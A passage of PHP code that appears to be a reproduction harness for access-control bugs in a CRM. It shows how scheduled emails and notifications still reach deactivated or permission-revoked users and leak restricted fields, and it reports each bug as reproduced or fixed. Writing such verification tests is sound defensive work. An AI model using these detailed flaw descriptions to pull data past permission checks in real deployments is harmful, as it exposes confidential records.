                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                ],
            ],
        );
        $deactivatedUser->set('emailAddress', 'bug21-inactive@example.com');
        $em->saveEntity($deactivatedUser);

        $revokedUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug21_revoked',
            $password,
            [
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                ],
            ],
        );
        $revokedUser->set('emailAddress', 'bug21-revoked@example.com');
        $em->saveEntity($revokedUser);

        $noCreateUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug21_nocreate',
            $password,
            [
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                ],
            ],
        );
        $noCreateUser->set('emailAddress', 'bug21-nocreate@example.com');
        $em->saveEntity($noCreateUser);

        $utc = new DateTimeZone('UTC');
        $futureSendAt = (new DateTimeImmutable('+10 minutes', $utc))->format('Y-m-d H:i:s');
        $pastSendAt = (new DateTimeImmutable('-2 minutes', $utc))->format('Y-m-d H:i:s');

        $createDraft = static function (
            string $userName,
            string $fromAddr,
            string $toAddr,
            string $subject,
        ) use ($applicationParams, $password, $futureSendAt): Email {
            $userApp = reproBootAuthenticatedApp($applicationParams, $userName, $password);
            /** @var ServiceContainer $services */
            $services = $userApp->getContainer()->get('recordServiceContainer');
            /** @var Email $draft */
            $draft = $services->get(Email::ENTITY_TYPE)->create((object) [
                'status' => Email::STATUS_DRAFT,
                'sendAt' => $futureSendAt,
                'name' => $subject,
                'body' => 'Body for ' . $subject,
                'isHtml' => false,
                'from' => $fromAddr,
                'to' => $toAddr,
            ], CreateParams::create())->getEntity();

            return $draft;
        };

        $activeDraft = $createDraft(
            'repro_bug21_active',
            'bug21-active@example.com',
            'bug21-rcpt-active@example.com',
            'BUG21_CONTROL_ACTIVE_DRAFT',
        );
        $deactivatedDraft = $createDraft(
            'repro_bug21_inactive',
            'bug21-inactive@example.com',
            'bug21-rcpt-inactive@example.com',
            'BUG21_DEACTIVATED_USER_DRAFT',
        );
        $revokedDraft = $createDraft(
            'repro_bug21_revoked',
            'bug21-revoked@example.com',
            'bug21-rcpt-revoked@example.com',
            'BUG21_REVOKED_USER_DRAFT',
        );
        $noCreateDraft = $createDraft(
            'repro_bug21_nocreate',
            'bug21-nocreate@example.com',
            'bug21-rcpt-nocreate@example.com',
            'BUG21_NOCREATE_USER_DRAFT',
        );
        $emailIds = [
            $activeDraft->getId(),
            $deactivatedDraft->getId(),
            $revokedDraft->getId(),
            $noCreateDraft->getId(),
        ];

        // Backdate send_at in DB without touching modified_by_id.
        $quotedIds = implode("','", $emailIds);
        $em->getSqlExecutor()->execute(
            "UPDATE email SET send_at = '{$pastSendAt}' WHERE id IN ('{$quotedIds}')"
        );

        // Deactivate user 2, revoke user 3's Email read/edit (keeping create=yes),
        // and decouple user 4 by revoking ONLY Email create=no (keeping read=own, edit=own).
        $deactivatedUser->set(User::FIELD_IS_ACTIVE, false);
        $em->saveEntity($deactivatedUser);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($deactivatedUser);

        reproUpdateUserRoleData($setupApp, $revokedUser, 'repro_bug21_revoked', [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
            ],
        ]);
        reproUpdateUserRoleData($setupApp, $noCreateUser, 'repro_bug21_nocreate', [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
            ],
        ]);

        /** @var AclManager $aclManager */
        $aclManager = $setupApp->getContainer()->getByClass(AclManager::class);
        /** @var User $revokedUserFetched */
        $revokedUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($revokedUser->getId());
        $revokedCanRead = $aclManager->checkEntityRead($revokedUserFetched, $revokedDraft);
        /** @var User $noCreateUserFetched */
        $noCreateUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($noCreateUser->getId());
        $noCreateCanRead = $aclManager->checkEntityRead($noCreateUserFetched, $noCreateDraft);
        $noCreateCanCreate = $aclManager->checkScope($noCreateUserFetched, Email::ENTITY_TYPE, Table::ACTION_CREATE);

        $capture = reproCreateSmtpCapture($applicationParams);
        $cronApp = new Application($capture['params']);
        $cronApp->setupSystemUser();

        /** @var SendScheduledEmails $job */
        $job = $cronApp->getInjectableFactory()->create(SendScheduledEmails::class);
        $job->run();

        $deliveries = ($capture['getDeliveries'])();
        $activeDelivered = false;
        $deactivatedDelivered = false;
        $revokedDelivered = false;
        $noCreateDelivered = false;
        foreach ($deliveries as $mail) {
            if (
                in_array('bug21-rcpt-active@example.com', $mail['to'], true)
                && str_contains($mail['subject'], 'BUG21_CONTROL_ACTIVE_DRAFT')
            ) {
                $activeDelivered = true;
            }
            if (
                in_array('bug21-rcpt-inactive@example.com', $mail['to'], true)
                && str_contains($mail['subject'], 'BUG21_DEACTIVATED_USER_DRAFT')
            ) {
                $deactivatedDelivered = true;
            }
            if (
                in_array('bug21-rcpt-revoked@example.com', $mail['to'], true)
                && str_contains($mail['subject'], 'BUG21_REVOKED_USER_DRAFT')
            ) {
                $revokedDelivered = true;
            }
            if (
                in_array('bug21-rcpt-nocreate@example.com', $mail['to'], true)
                && str_contains($mail['subject'], 'BUG21_NOCREATE_USER_DRAFT')
            ) {
                $noCreateDelivered = true;
            }
        }

        $fetchRow = static function (string $id) use ($em): array|false {
            /** @var array<string, mixed>|false $row */
            $row = $em->getSqlExecutor()
                ->execute("SELECT status, modified_by_id FROM email WHERE id = '{$id}' AND deleted = 0")
                ->fetch(\PDO::FETCH_ASSOC);

            return $row;
        };

        $activeRow = $fetchRow($activeDraft->getId());
        $deactivatedRow = $fetchRow($deactivatedDraft->getId());
        $revokedRow = $fetchRow($revokedDraft->getId());
        $noCreateRow = $fetchRow($noCreateDraft->getId());
        $rowsExist = is_array($activeRow)
            && is_array($deactivatedRow)
            && is_array($revokedRow)
            && is_array($noCreateRow);

        $activeStatus = is_array($activeRow) ? (string) ($activeRow['status'] ?? '') : '';
        $activeModifiedBy = is_array($activeRow) ? (string) ($activeRow['modified_by_id'] ?? '') : '';
        $deactivatedStatus = is_array($deactivatedRow) ? (string) ($deactivatedRow['status'] ?? '') : '';
        $revokedStatus = is_array($revokedRow) ? (string) ($revokedRow['status'] ?? '') : '';
        $noCreateStatus = is_array($noCreateRow) ? (string) ($noCreateRow['status'] ?? '') : '';
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $emailIds): void {
                if ($emailIds !== []) {
                    $quoted = implode("','", $emailIds);
                    $em->getSqlExecutor()->execute(
                        "UPDATE email SET send_at = NULL WHERE id IN ('{$quoted}') AND status = 'Draft'"
                    );
                }
            },
            $restoreSmtp,
        );
    }

    if (
        !$rowsExist
        || !$activeDelivered
        || $activeStatus !== Email::STATUS_SENT
        || $revokedCanRead
        || !$noCreateCanRead
        || $noCreateCanCreate
    ) {
        $status = 'ERROR';
    } elseif ($deactivatedDelivered || $revokedDelivered || $noCreateDelivered || $activeModifiedBy === 'system') {
        $status = 'REPRODUCED';
    } elseif (
        $deactivatedStatus !== Email::STATUS_SENT
        && $revokedStatus !== Email::STATUS_SENT
        && $noCreateStatus !== Email::STATUS_SENT
        && $activeModifiedBy === $activeUser->getId()
    ) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_21_ID,
        'status' => $status,
        'expected' => 'Active user scheduled draft is sent with modified_by_id=userId (positive control), '
            . 'while deactivated, revoked-read (create=yes,read=no), and revoked-create (create=no,read=own) '
            . 'users scheduled drafts are NOT sent.',
        'actual' => sprintf(
            'activeControl(delivered=%s, status=%s, modifiedBy=%s); deactivated(delivered=%s, status=%s); '
            . 'revokedRead(canRead=%s, delivered=%s, status=%s); '
            . 'revokedCreate(canCreate=%s, canRead=%s, delivered=%s, status=%s).',
            $activeDelivered ? 'YES' : 'NO',
            $activeStatus,
            $activeModifiedBy,
            $deactivatedDelivered ? 'YES' : 'NO',
            $deactivatedStatus,
            $revokedCanRead ? 'true' : 'false',
            $revokedDelivered ? 'YES' : 'NO',
            $revokedStatus,
            $noCreateCanCreate ? 'true' : 'false',
            $noCreateCanRead ? 'true' : 'false',
            $noCreateDelivered ? 'YES' : 'NO',
            $noCreateStatus,
        ),
        'evidence' => [
            'activeUserId' => $activeUser->getId(),
            'activeDelivered' => $activeDelivered,
            'activeStatus' => $activeStatus,
            'activeModifiedBy' => $activeModifiedBy,
            'deactivatedDelivered' => $deactivatedDelivered,
            'deactivatedStatus' => $deactivatedStatus,
            'revokedCanRead' => $revokedCanRead,
            'revokedDelivered' => $revokedDelivered,
            'revokedStatus' => $revokedStatus,
            'noCreateCanCreate' => $noCreateCanCreate,
            'noCreateCanRead' => $noCreateCanRead,
            'noCreateDelivered' => $noCreateDelivered,
            'noCreateStatus' => $noCreateStatus,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-22: SendEmailNotifications (EmailNotification\Processor) checks neither $user->isActive()
 * nor entity-level read/stream ACL on the parent record, emailing confidential Note posts and
 * @mentions to deactivated and revoked-ACL users.
 *
 * @return array<string, mixed>
 */
function runBug22EmailNotificationsDeactivatedAndRevokedAclLeak(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_22_ID];
    $password = 'Bug22Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $restoreSmtp = reproEnableTempSystemSmtp($setupApp, 'bug22-system@example.com', [
        'mentionEmailNotifications' => true,
        'streamEmailNotifications' => true,
        'streamEmailNotificationsEntityList' => [CaseObj::ENTITY_TYPE],
        'streamEmailNotificationsTypeList' => [
            Note::TYPE_POST,
            Note::TYPE_STATUS,
            Note::TYPE_EMAIL_RECEIVED,
        ],
    ]);

    $notifIds = [];
    $seededNoteIds = [];
    try {
        $authEmail = 'bug22-auth@example.com';
        $revokedEmail = 'bug22-revoked@example.com';
        $streamNoEmail = 'bug22-streamno@example.com';
        $noEmailPermEmail = 'bug22-noemailperm@example.com';
        $deactivatedEmail = 'bug22-inactive@example.com';

        $createNotifUser = static function (string $userName, string $emailAddr) use ($setupApp, $em, $password): User {
            $u = reproCreateRegularUserWithRole($setupApp, $userName, $password, [
                CaseObj::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_STREAM => Table::LEVEL_ALL,
                ],
                Email::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_ALL,
                ],
            ]);
            $u->set('emailAddress', $emailAddr);
            $em->saveEntity($u);

            $prefs = $em->getEntityById(Preferences::ENTITY_TYPE, $u->getId());
            if (!$prefs instanceof Preferences) {
                throw new RuntimeException("Preferences missing for {$userName}.");
            }
            $prefs->set('receiveMentionEmailNotifications', true);
            $prefs->set('receiveStreamEmailNotifications', true);
            $em->saveEntity($prefs);

            return $u;
        };

        $authUser = $createNotifUser('repro_bug22_auth', $authEmail);
        $revokedUser = $createNotifUser('repro_bug22_revoked', $revokedEmail);
        $streamNoUser = $createNotifUser('repro_bug22_streamno', $streamNoEmail);
        $noEmailPermUser = $createNotifUser('repro_bug22_noemailperm', $noEmailPermEmail);
        $deactivatedUser = $createNotifUser('repro_bug22_inactive', $deactivatedEmail);

        $secretCaseTitle = 'BUG22_SECRET_CASE_TITLE';
        $case = $em->createEntity(CaseObj::ENTITY_TYPE, [
            'name' => $secretCaseTitle,
        ]);

        /** @var StreamService $streamService */
        $streamService = $setupApp->getInjectableFactory()->create(StreamService::class);
        foreach ([
            $authUser->getId(),
            $revokedUser->getId(),
            $streamNoUser->getId(),
            $noEmailPermUser->getId(),
            $deactivatedUser->getId(),
        ] as $uid) {
            $streamService->followEntity($case, $uid, false);
        }

        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
        /** @var ServiceContainer $adminServices */
        $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
        $noteSvc = $adminServices->get(Note::ENTITY_TYPE);

        $postToken = 'BUG22_SECRET_POST_TOKEN';
        $postNote = $noteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
            'post' => $postToken,
        ], CreateParams::create())->getEntity();

        $mentionToken = 'BUG22_SECRET_MENTION_TOKEN';
        $mentionNote = $noteSvc->create((object) [
            'type' => Note::TYPE_POST,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
            'post' => $mentionToken . ' @repro_bug22_auth @repro_bug22_revoked @repro_bug22_streamno @repro_bug22_inactive',
        ], CreateParams::create())->getEntity();

        $statusNote = $em->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_UPDATE,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
            'data' => (object) [
                'field' => 'status',
                'value' => 'Assigned',
            ],
        ]);

        $emailRecSubjectToken = 'BUG22_SECRET_INBOUND_SUBJECT';
        $emailRecBodyToken = 'BUG22_SECRET_INBOUND_BODY';
        $inboundEmail = $em->createEntity(Email::ENTITY_TYPE, [
            'name' => $emailRecSubjectToken,
            'status' => Email::STATUS_ARCHIVED,
            'isHtml' => false,
            'body' => $emailRecBodyToken,
            'bodyPlain' => $emailRecBodyToken,
            'from' => 'outside-client@example.test',
            'to' => 'support-desk@example.test',
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
        ]);
        $emailRecNote = $em->createEntity(Note::ENTITY_TYPE, [
            'type' => Note::TYPE_EMAIL_RECEIVED,
            'parentType' => CaseObj::ENTITY_TYPE,
            'parentId' => $case->getId(),
            'relatedType' => Email::ENTITY_TYPE,
            'relatedId' => $inboundEmail->getId(),
            'post' => $emailRecBodyToken,
            'data' => (object) [
                'emailId' => $inboundEmail->getId(),
                'emailName' => $emailRecSubjectToken,
                'fromString' => 'outside-client@example.test',
            ],
        ]);

        $trackedUserIds = [
            $authUser->getId(),
            $revokedUser->getId(),
            $streamNoUser->getId(),
            $noEmailPermUser->getId(),
            $deactivatedUser->getId(),
        ];
        $quotedTracked = implode("','", $trackedUserIds);

        $postNotifRows = $em->getSqlExecutor()
            ->execute(
                "SELECT id FROM notification WHERE type = 'Note' AND related_id = '{$postNote->getId()}' "
                . "AND user_id IN ('{$quotedTracked}') AND deleted = 0"
            )
            ->fetchAll(\PDO::FETCH_COLUMN);
        $seededNoteIds = [
            $postNote->getId(),
            $mentionNote->getId(),
            $statusNote->getId(),
            $emailRecNote->getId(),
        ];
        $mentionNotifRows = $em->getSqlExecutor()
            ->execute(
                "SELECT id FROM notification WHERE type = 'MentionInPost' AND related_id = '{$mentionNote->getId()}' "
                . "AND user_id IN ('{$quotedTracked}') AND deleted = 0"
            )
            ->fetchAll(\PDO::FETCH_COLUMN);
        $statusNotifRows = $em->getSqlExecutor()
            ->execute(
                "SELECT id FROM notification WHERE type = 'Note' AND related_id = '{$statusNote->getId()}' "
                . "AND user_id IN ('{$quotedTracked}') AND deleted = 0"
            )
            ->fetchAll(\PDO::FETCH_COLUMN);
        $emailRecNotifRows = $em->getSqlExecutor()
            ->execute(
                "SELECT id FROM notification WHERE type = 'Note' AND related_id = '{$emailRecNote->getId()}' "
                . "AND user_id IN ('{$quotedTracked}') AND deleted = 0"
            )
            ->fetchAll(\PDO::FETCH_COLUMN);

        $setupNotifsValid = count($postNotifRows) === 5
            && count($mentionNotifRows) === 4
            && count($statusNotifRows) === 5
            && count($emailRecNotifRows) === 5;
        foreach (array_merge($postNotifRows, $mentionNotifRows, $statusNotifRows, $emailRecNotifRows) as $nid) {
            $notifIds[] = (string) $nid;
        }

        // Backdate notifications by 2 minutes UTC to clear the 30s emailNotificationsDelay.
        if ($notifIds !== []) {
            $pastCreated = (new DateTimeImmutable('-2 minutes', new DateTimeZone('UTC')))->format('Y-m-d H:i:s');
            $quotedNotifs = implode("','", $notifIds);
            $em->getSqlExecutor()->execute(
                "UPDATE notification SET created_at = '{$pastCreated}' WHERE id IN ('{$quotedNotifs}')"
            );
        }

        // Deactivate user 5, revoke user 2's Case read+stream, revoke ONLY Case stream on user 3 (read=all, stream=no),
        // and revoke ONLY Email read on user 4 (Case read=all, stream=all, Email read=no).
        $deactivatedUser->set(User::FIELD_IS_ACTIVE, false);
        $em->saveEntity($deactivatedUser);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($deactivatedUser);

        reproUpdateUserRoleData($setupApp, $revokedUser, 'repro_bug22_revoked', [
            CaseObj::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_STREAM => Table::LEVEL_NO,
            ],
            Email::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ]);
        reproUpdateUserRoleData($setupApp, $streamNoUser, 'repro_bug22_streamno', [
            CaseObj::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_STREAM => Table::LEVEL_NO,
            ],
            Email::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ]);
        reproUpdateUserRoleData($setupApp, $noEmailPermUser, 'repro_bug22_noemailperm', [
            CaseObj::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_STREAM => Table::LEVEL_ALL,
            ],
            Email::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_NO,
            ],
        ]);

        /** @var AclManager $aclManager */
        $aclManager = $setupApp->getContainer()->getByClass(AclManager::class);
        /** @var User $revokedUserFetched */
        $revokedUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($revokedUser->getId());
        $revokedCanRead = $aclManager->checkEntityRead($revokedUserFetched, $case);
        /** @var User $streamNoUserFetched */
        $streamNoUserFetched = $em->getRDBRepositoryByClass(User::class)->getById($streamNoUser->getId());
        $streamNoCanRead = $aclManager->checkEntityRead($streamNoUserFetched, $case);
        $streamNoCanStream = $aclManager->checkEntityStream($streamNoUserFetched, $case);
        /** @var User $noEmailPermFetched */
        $noEmailPermFetched = $em->getRDBRepositoryByClass(User::class)->getById($noEmailPermUser->getId());
        $noEmailPermCanReadEmail = $aclManager->checkEntityRead($noEmailPermFetched, $inboundEmail);

        $capture = reproCreateSmtpCapture($applicationParams);
        $cronApp = new Application($capture['params']);
        $cronApp->setupSystemUser();

        /** @var SendEmailNotifications $job */
        $job = $cronApp->getInjectableFactory()->create(SendEmailNotifications::class);
        $job->run();

        $deliveries = ($capture['getDeliveries'])();
        $hasDelivery = static function (string $emailAddr, string $token) use ($deliveries): bool {
            foreach ($deliveries as $mail) {
                if (!in_array($emailAddr, $mail['to'], true)) {
                    continue;
                }
                if (
                    str_contains($mail['subject'], $token)
                    || str_contains($mail['htmlBody'], $token)
                    || str_contains($mail['textBody'], $token)
                ) {
                    return true;
                }
            }

            return false;
        };
        $hasStatusDelivery = static function (string $emailAddr) use ($deliveries, $secretCaseTitle): bool {
            foreach ($deliveries as $mail) {
                if (!in_array($emailAddr, $mail['to'], true)) {
                    continue;
                }
                $haystack = $mail['subject'] . "\n" . $mail['htmlBody'] . "\n" . $mail['textBody'];
                if (str_contains($haystack, $secretCaseTitle) && str_contains($haystack, 'Assigned')) {
                    return true;
                }
            }

            return false;
        };

        $postAuthReceived = $hasDelivery($authEmail, $postToken);
        $postRevokedLeaked = $hasDelivery($revokedEmail, $postToken);
        $postStreamNoLeaked = $hasDelivery($streamNoEmail, $postToken);
        $postDeactivatedLeaked = $hasDelivery($deactivatedEmail, $postToken);

        $mentionAuthReceived = $hasDelivery($authEmail, $mentionToken);
        $mentionRevokedLeaked = $hasDelivery($revokedEmail, $mentionToken);
        $mentionStreamNoLeaked = $hasDelivery($streamNoEmail, $mentionToken);
        $mentionDeactivatedLeaked = $hasDelivery($deactivatedEmail, $mentionToken);

        $statusAuthReceived = $hasStatusDelivery($authEmail);
        $statusRevokedLeaked = $hasStatusDelivery($revokedEmail);
        $statusStreamNoLeaked = $hasStatusDelivery($streamNoEmail);
        $statusDeactivatedLeaked = $hasStatusDelivery($deactivatedEmail);

        $emailRecAuthReceived = $hasDelivery($authEmail, $emailRecSubjectToken)
            || $hasDelivery($authEmail, $emailRecBodyToken);
        $emailRecRevokedLeaked = $hasDelivery($revokedEmail, $emailRecSubjectToken)
            || $hasDelivery($revokedEmail, $emailRecBodyToken);
        $emailRecStreamNoLeaked = $hasDelivery($streamNoEmail, $emailRecSubjectToken)
            || $hasDelivery($streamNoEmail, $emailRecBodyToken);
        $emailRecNoEmailPermLeaked = $hasDelivery($noEmailPermEmail, $emailRecSubjectToken)
            || $hasDelivery($noEmailPermEmail, $emailRecBodyToken);
        $emailRecDeactivatedLeaked = $hasDelivery($deactivatedEmail, $emailRecSubjectToken)
            || $hasDelivery($deactivatedEmail, $emailRecBodyToken);
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $notifIds): void {
                if ($notifIds !== []) {
                    $quotedNotifs = implode("','", $notifIds);
                    $em->getSqlExecutor()->execute(
                        "UPDATE notification SET `read` = 1 WHERE id IN ('{$quotedNotifs}')"
                    );
                }
            },
            static function () use ($em, $seededNoteIds): void {
                if ($seededNoteIds !== []) {
                    $quotedSeededNotes = implode("','", $seededNoteIds);
                    $em->getSqlExecutor()->execute(
                        "UPDATE notification SET `read` = 1 WHERE related_id IN ('{$quotedSeededNotes}')"
                    );
                }
            },
            $restoreSmtp,
        );
    }

    $aclSanityOk = !$revokedCanRead
        && $streamNoCanRead
        && !$streamNoCanStream
        && !$noEmailPermCanReadEmail;

    if (
        !$setupNotifsValid
        || !$aclSanityOk
        || !$postAuthReceived
        || !$mentionAuthReceived
        || !$statusAuthReceived
        || !$emailRecAuthReceived
    ) {
        $status = 'ERROR';
    } elseif (
        $postRevokedLeaked
        || $postStreamNoLeaked
        || $postDeactivatedLeaked
        || $mentionRevokedLeaked
        || $mentionStreamNoLeaked
        || $mentionDeactivatedLeaked
        || $statusRevokedLeaked
        || $statusStreamNoLeaked
        || $statusDeactivatedLeaked
        || $emailRecRevokedLeaked
        || $emailRecStreamNoLeaked
        || $emailRecNoEmailPermLeaked
        || $emailRecDeactivatedLeaked
    ) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_22_ID,
        'status' => $status,
        'expected' => 'Active authorized follower receives Post, Mention, Status, and EmailReceived notification emails '
            . '(positive controls), while deactivated, read=no, decoupled stream=no (Case read=all), and Email read=no '
            . 'users receive no unauthorized notifications across all 4 handlers.',
        'actual' => sprintf(
            'setup=%s, acl=%s; post[auth=%s,rev=%s,strNo=%s,deact=%s]; mention[auth=%s,rev=%s,strNo=%s,deact=%s]; '
            . 'status[auth=%s,rev=%s,strNo=%s,deact=%s]; emailRec[auth=%s,rev=%s,strNo=%s,noEmail=%s,deact=%s].',
            $setupNotifsValid ? 'YES' : 'NO',
            $aclSanityOk ? 'YES' : 'NO',
            $postAuthReceived ? 'YES' : 'NO',
            $postRevokedLeaked ? 'YES' : 'NO',
            $postStreamNoLeaked ? 'YES' : 'NO',
            $postDeactivatedLeaked ? 'YES' : 'NO',
            $mentionAuthReceived ? 'YES' : 'NO',
            $mentionRevokedLeaked ? 'YES' : 'NO',
            $mentionStreamNoLeaked ? 'YES' : 'NO',
            $mentionDeactivatedLeaked ? 'YES' : 'NO',
            $statusAuthReceived ? 'YES' : 'NO',
            $statusRevokedLeaked ? 'YES' : 'NO',
            $statusStreamNoLeaked ? 'YES' : 'NO',
            $statusDeactivatedLeaked ? 'YES' : 'NO',
            $emailRecAuthReceived ? 'YES' : 'NO',
            $emailRecRevokedLeaked ? 'YES' : 'NO',
            $emailRecStreamNoLeaked ? 'YES' : 'NO',
            $emailRecNoEmailPermLeaked ? 'YES' : 'NO',
            $emailRecDeactivatedLeaked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'setupNotifsValid' => $setupNotifsValid,
            'postNotifCount' => count($postNotifRows),
            'mentionNotifCount' => count($mentionNotifRows),
            'statusNotifCount' => count($statusNotifRows),
            'emailRecNotifCount' => count($emailRecNotifRows),
            'aclSanityOk' => $aclSanityOk,
            'revokedCanRead' => $revokedCanRead,
            'streamNoCanRead' => $streamNoCanRead,
            'streamNoCanStream' => $streamNoCanStream,
            'noEmailPermCanReadEmail' => $noEmailPermCanReadEmail,
            'postAuthReceived' => $postAuthReceived,
            'postRevokedLeaked' => $postRevokedLeaked,
            'postStreamNoLeaked' => $postStreamNoLeaked,
            'postDeactivatedLeaked' => $postDeactivatedLeaked,
            'mentionAuthReceived' => $mentionAuthReceived,
            'mentionRevokedLeaked' => $mentionRevokedLeaked,
            'mentionStreamNoLeaked' => $mentionStreamNoLeaked,
            'mentionDeactivatedLeaked' => $mentionDeactivatedLeaked,
            'statusAuthReceived' => $statusAuthReceived,
            'statusRevokedLeaked' => $statusRevokedLeaked,
            'statusStreamNoLeaked' => $statusStreamNoLeaked,
            'statusDeactivatedLeaked' => $statusDeactivatedLeaked,
            'emailRecAuthReceived' => $emailRecAuthReceived,
            'emailRecRevokedLeaked' => $emailRecRevokedLeaked,
            'emailRecStreamNoLeaked' => $emailRecStreamNoLeaked,
            'emailRecNoEmailPermLeaked' => $emailRecNoEmailPermLeaked,
            'emailRecDeactivatedLeaked' => $emailRecDeactivatedLeaked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-23: NotifyAboutAssignment (AssignmentProcessor) checks neither $user->isActive() nor
 * entity-level read ACL, and calls HtmlizerFactory::create(true) (skipAcl=true), leaking
 * field-level read=no attributes (Meeting.description) even to active users.
 *
 * @return array<string, mixed>
 */
function runBug23AssignmentNotificationDeactivatedAndFieldAclLeak(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_23_ID];
    $password = 'Bug23Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $restoreSmtp = reproEnableTempSystemSmtp($setupApp, 'bug23-system@example.com', [
        'assignmentEmailNotifications' => true,
        'assignmentEmailNotificationsEntityList' => ['Lead', 'Opportunity', 'Task', 'Case', 'Meeting'],
    ]);

    $queuedJobIds = [];
    try {
        $authEmail = 'bug23-auth@example.com';
        $fieldAclEmail = 'bug23-fieldacl@example.com';
        $revokedEmail = 'bug23-revoked@example.com';
        $deactivatedEmail = 'bug23-inactive@example.com';

        /**
         * @param array<string, mixed> $extraRoleAttrs
         */
        $createAssignUser = static function (
            string $userName,
            string $emailAddr,
            array $extraRoleAttrs = [],
        ) use ($setupApp, $em, $password): User {
            $u = reproCreateRegularUserWithRole(
                $setupApp,
                $userName,
                $password,
                [
                    Meeting::ENTITY_TYPE => [
                        Table::ACTION_READ => Table::LEVEL_ALL,
                    ],
                ],
                $extraRoleAttrs,
            );
            $u->set('emailAddress', $emailAddr);
            $em->saveEntity($u);

            $prefs = $em->getEntityById(Preferences::ENTITY_TYPE, $u->getId());
            if (!$prefs instanceof Preferences) {
                throw new RuntimeException("Preferences missing for {$userName}.");
            }
            $prefs->set('receiveAssignmentEmailNotifications', true);
            $em->saveEntity($prefs);

            return $u;
        };

        $authUser = $createAssignUser('repro_bug23_auth', $authEmail);
        $fieldAclUser = $createAssignUser('repro_bug23_fieldacl', $fieldAclEmail, [
            Role::FIELD_FIELD_DATA => (object) [
                Meeting::ENTITY_TYPE => (object) [
                    'description' => (object) [
                        Table::ACTION_READ => Table::LEVEL_NO,
                        Table::ACTION_EDIT => Table::LEVEL_NO,
                    ],
                ],
            ],
        ]);
        $revokedUser = $createAssignUser('repro_bug23_revoked', $revokedEmail);
        $deactivatedUser = $createAssignUser('repro_bug23_inactive', $deactivatedEmail);

        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
        /** @var ServiceContainer $adminServices */
        $adminServices = $adminApp->getContainer()->get('recordServiceContainer');
        $meetingSvc = $adminServices->get(Meeting::ENTITY_TYPE);

        $utc = new DateTimeZone('UTC');
        $startAt = (new DateTimeImmutable('+1 hour', $utc))->format('Y-m-d H:i:s');
        $endAt = (new DateTimeImmutable('+2 hours', $utc))->format('Y-m-d H:i:s');

        $createMeeting = static function (
            string $name,
            string $description,
            string $assignedUserId,
        ) use ($meetingSvc, $startAt, $endAt): Meeting {
            /** @var Meeting $m */
            $m = $meetingSvc->create((object) [
                'name' => $name,
                'description' => $description,
                'status' => Meeting::STATUS_PLANNED,
                'dateStart' => $startAt,
                'dateEnd' => $endAt,
                'assignedUserId' => $assignedUserId,
            ], CreateParams::create())->getEntity();

            return $m;
        };

        $authMeeting = $createMeeting('BUG23_CTRL_MEETING', 'BUG23_CTRL_VISIBLE_DESC', $authUser->getId());
        $fieldAclMeeting = $createMeeting('BUG23_FIELDACL_MEETING', 'BUG23_FIELDACL_SECRET_DESC', $fieldAclUser->getId());
        $revokedMeeting = $createMeeting('BUG23_REVOKED_MEETING', 'BUG23_REVOKED_SECRET_DESC', $revokedUser->getId());
        $deactivatedMeeting = $createMeeting('BUG23_DEACTIVATED_MEETING', 'BUG23_DEACTIVATED_SECRET_DESC', $deactivatedUser->getId());

        $targetMeetingIds = [
